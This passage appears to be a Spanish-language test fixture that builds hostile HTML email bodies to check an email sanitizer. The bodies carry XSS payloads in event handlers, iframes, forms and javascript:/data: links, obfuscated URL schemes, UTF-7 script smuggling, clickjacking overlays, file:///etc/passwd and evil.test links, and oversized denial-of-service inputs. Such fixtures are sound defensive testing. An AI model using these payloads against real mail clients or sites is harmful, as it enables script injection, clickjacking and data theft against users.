    otro("meta", "object-embed-applet", `<object data="${u("obj1")}" type="text/html"></object><object data="data:text/html,<script>${EJECUTA(E, "obj2")}</script>"></object><embed src="${u("emb1")}"><embed src="data:text/html,<script>${EJECUTA(E, "emb2")}</script>"><applet code="x" archive="${u("app1.jar")}"></applet>`);
    otro("meta", "iframe-frame-frameset", `<iframe src="${u("fr1")}"></iframe><iframe srcdoc="<script>${EJECUTA(E, "fr2")}</script><img src='${u("fr3")}'>"></iframe><iframe src="javascript:${EJECUTA(E, "fr4")}"></iframe><iframe src="data:text/html,<script>${EJECUTA(E, "fr5")}</script>"></iframe><frameset><frame src="${u("fr6")}"></frameset>`);
    otro("meta", "iframe-anidado-mismo-origen", `<iframe src="/correo/"></iframe><iframe src="/api/v1/correo/cuentas"></iframe><iframe src="about:blank"></iframe><iframe name="x" src="about:srcdoc"></iframe>`);
    otro("meta", "audio-video", `<video src="${u("vid1.mp4")}" poster="${u("vid2.gif")}" autoplay onerror="${EJECUTA(E, "vid3")}"><source src="${u("vid4.mp4")}"><track src="${u("vid5.vtt")}" default></video><audio src="${u("aud1.mp3")}" autoplay controls></audio><bgsound src="${u("aud2.wav")}">`);
    otro("meta", "marquee-y-viejos", `<marquee onstart="${EJECUTA(E, "mq1")}">x</marquee><isindex action="javascript:${EJECUTA(E, "mq2")}"><keygen><command><menu><body onpageshow="${EJECUTA(E, "mq3")}">`);
    otro("meta", "eventos-de-toda-la-vida", ["onload", "onerror", "onclick", "onmouseover", "onfocus", "onblur", "onanimationstart", "ontransitionend", "onpointerdown", "onauxclick", "oncontextmenu", "onwheel", "ontoggle", "onbeforeinput"].map((ev, i) => `<div ${ev}="${EJECUTA(E, `ev${i}`)}" tabindex=0 style="animation:k 1s">x</div>`).join(""));
    otro("meta", "autofocus-y-contenteditable", `<div contenteditable autofocus onfocus="${EJECUTA(E, "af1")}">x</div><a href="https://ejemplo.org" autofocus onfocus="${EJECUTA(E, "af2")}">y</a>`);

    // ─── Formularios ──────────────────────────────────────────────────────────────────────────────────────────────
    otro("formulario", "post-a-fuera", `<form action="${u("form1")}" method="post"><input name="x" value="y"><input type="submit" value="Enviar"></form>`);
    otro("formulario", "formaction-y-boton", `<form><button formaction="${u("form2")}" formmethod="post">Pulsa</button><input type="image" src="${u("form3.gif")}" formaction="${u("form4")}"></form>`);
    otro("formulario", "target-top", `<form action="${u("form5")}" target="_top"><input type="submit" value="Arriba"></form><form action="${u("form6")}" target="_blank"><input type="submit" value="Nueva"></form>`);
    otro("formulario", "get-al-mismo-origen", `<form action="/api/v1/correo/acciones/marcar" method="get"><input name="ids" value="x"><input type="submit" value="Marcar"></form><form action="/correo/" method="post"><input type="submit" value="Otro"></form>`);
    otro("formulario", "dentro-de-enlace-y-form-anidado", `<form action="${u("form7")}"><form action="${u("form8")}"><a href="https://ejemplo.org"><button>b</button></a></form></form>`);
    otro("formulario", "controles-varios", `<select onchange="${EJECUTA(E, "form9")}"><option>a</option></select><textarea autofocus onfocus="${EJECUTA(E, "form10")}"></textarea><input autofocus onfocus="${EJECUTA(E, "form11")}" type="text"><input type="file"><input type="password" name="p">`);
    otro("formulario", "form-por-atributo", `<form id="f" action="${u("form12")}" method="post"></form><button form="f">Envía</button><input type="submit" form="f" value="Otro">`);

    // ─── Enlaces ──────────────────────────────────────────────────────────────────────────────────────────────────
    otro("enlace", "target", ["_self", "_top", "_parent", "_blank", "ventana", ""].map((t, i) => `<a href="${u(`enl${i}`)}" target="${t}">enlace ${t || "sin target"}</a> `).join(""));
    otro("enlace", "rel-ping-download", `<a href="${u("enl6")}" rel="opener" ping="${u("enl7")}" download="x.exe" referrerpolicy="unsafe-url">uno</a> <a href="${u("enl8")}" download>dos</a> <a href="${u("enl9")}" rel="noreferrer opener" target="_blank">tres</a>`);
    otro("enlace", "esquemas-malos", ["javascript:" + EJECUTA(E, "enl10"), "data:text/html,<script>" + EJECUTA(E, "enl11") + "</script>", "vbscript:x", "file:///etc/passwd", "ftp://evil.test/x", "ws://evil.test/x", "blob:" + E.http + "/x", "about:blank", "view-source:" + u("enl12"), "chrome://settings", "intent://x#Intent;end", "//evil.test/enl13", "/api/v1/correo/cuentas", "#x", "?x=1", "tel:+3400000", "sms:+3400000"].map((h, i) => `<a href="${h.replace(/"/g, "&quot;")}" target="_blank">e${i}</a> `).join(""));
    otro("enlace", "esquemas-disfrazados", [" javascript:" + EJECUTA(E, "enl14"), "java\tscript:" + EJECUTA(E, "enl15"), "java\nscript:" + EJECUTA(E, "enl16"), "&#106;avascript:" + EJECUTA(E, "enl17"), "JaVaScRiPt:" + EJECUTA(E, "enl18"), "\u0001javascript:" + EJECUTA(E, "enl19"), "https:\\\\evil.test\\enl20", "https:/evil.test/enl21", "hxxps://evil.test/enl22", "http\u200b://evil.test/enl23", "ｈｔｔｐ://evil.test/enl24"].map((h, i) => `<a href="${h.replace(/"/g, "&quot;")}">d${i}</a> `).join(""));
    otro("enlace", "http-validos", `<a href="${u("enl25")}">http</a> <a href="${s("enl26")}">https</a> <a href="mailto:ana@ejemplo.com?subject=x&body=${u("enl27")}">correo</a> <a href="HTTPS://EJEMPLO.ORG/enl28">mayúsculas</a> <a href="https://usuario:clave@ejemplo.org/enl29">con usuario</a>`);
    otro("enlace", "area-y-map", `<img src="data:image/gif;base64,R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7" usemap="#m" width="200" height="200"><map name="m"><area shape="default" href="${u("enl30")}" target="_top"><area shape="rect" coords="0,0,200,200" href="javascript:${EJECUTA(E, "enl31")}"></map>`);
    otro("enlace", "enlaces-gigantes-y-muchos", `<a href="https://ejemplo.org/${"a".repeat(100_000)}">largo</a>` + Array.from({ length: 300 }, (_, i) => `<a href="${u(`mu${i}`)}">m${i}</a>`).join(" "));
    otro("enlace", "enlace-cubre-todo", `<a href="${u("enl32")}" style="position:fixed;inset:0;display:block;width:100vw;height:100vh;opacity:0.01;z-index:99999">cubre</a>${BASE}`);
    otro("enlace", "texto-del-enlace-hostil", `<a href="${u("enl33")}"><img src=x onerror="${EJECUTA(E, "enl34")}"><script>${EJECUTA(E, "enl35")}</script>&lt;img src=x onerror=alert(1)&gt;<b>negrita</b></a><a href="${u("enl36")}">${"<".repeat(50)}script${">".repeat(50)}</a>`);

    // ─── Varios ───────────────────────────────────────────────────────────────────────────────────────────────────
    otro("varios", "xml-y-doctype", `<?xml version="1.0"?><?xml-stylesheet href="${u("v1.xsl")}" type="text/xsl"?><!DOCTYPE html [<!ENTITY x SYSTEM "${u("v2.dtd")}">]><html xmlns="http://www.w3.org/1999/xhtml"><body><p>&x;</p><script xmlns="http://www.w3.org/1999/xhtml">${EJECUTA(E, "v3")}</script></body></html>`);
    otro("varios", "documento-entero", `<!DOCTYPE html><html onload="${EJECUTA(E, "v4")}"><head><title>x</title><script>${EJECUTA(E, "v5")}</script><meta charset="utf-7"><style>.t{background:url(${u("v6.gif")})}</style></head><body onload="${EJECUTA(E, "v7")}"><p class="t">cuerpo</p></body></html>`);
    otro("varios", "utf7-y-bom", `\ufeff+ADw-script+AD4-${EJECUTA(E, "v8")}+ADw-/script+AD4-<meta http-equiv="content-type" content="text/html; charset=utf-7">`);
    otro("varios", "texto-enorme", `<p>${"x".repeat(2_000_000)}</p>`);
    otro("varios", "anidado-profundisimo", "<div>".repeat(20_000) + "x" + "</div>".repeat(20_000));
    otro("varios", "tablas-enormes", `<table>${"<tr><td>x</td><td>y</td></tr>".repeat(5_000)}</table>`);
    otro("varios", "alto-gigante-con-atributos", `<table height="99999999"><tr><td height="99999999" width="99999999">x</td></tr></table><img width="99999999" height="99999999" src="data:image/gif;base64,R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7"><font size="99999">grande</font>`);
    otro("varios", "caracteres-de-direccion", `<p dir="rtl">\u202egnp.exe</p><p>\u202d${"\u202e".repeat(100)}x</p><bdo dir="rtl">x</bdo><p style="direction:rtl;unicode-bidi:bidi-override">x</p>`);
    otro("varios", "pestana-y-titulo", `<title>Cambio el título</title><link rel="icon" href="${u("v9.ico")}"><a id="x" href="https://ejemplo.org" target="_blank" rel="opener">x</a>`);
    otro("varios", "postmessage-y-nombre", `<iframe name="atenea" src="about:blank"></iframe><a href="https://ejemplo.org" target="atenea">a</a><p name="x" id="name">n</p>`);
    otro("varios", "html-vacio-y-solo-espacios", `   \n\t  `);

    return lista;
}

/** Un correo normal, de referencia: la página de fuera tiene que quedar igual con él que con cualquier ataque. */
export const CORREO_NORMAL = `<p>Hola Ana:</p><p>Te paso el <b>presupuesto</b>.</p>`;
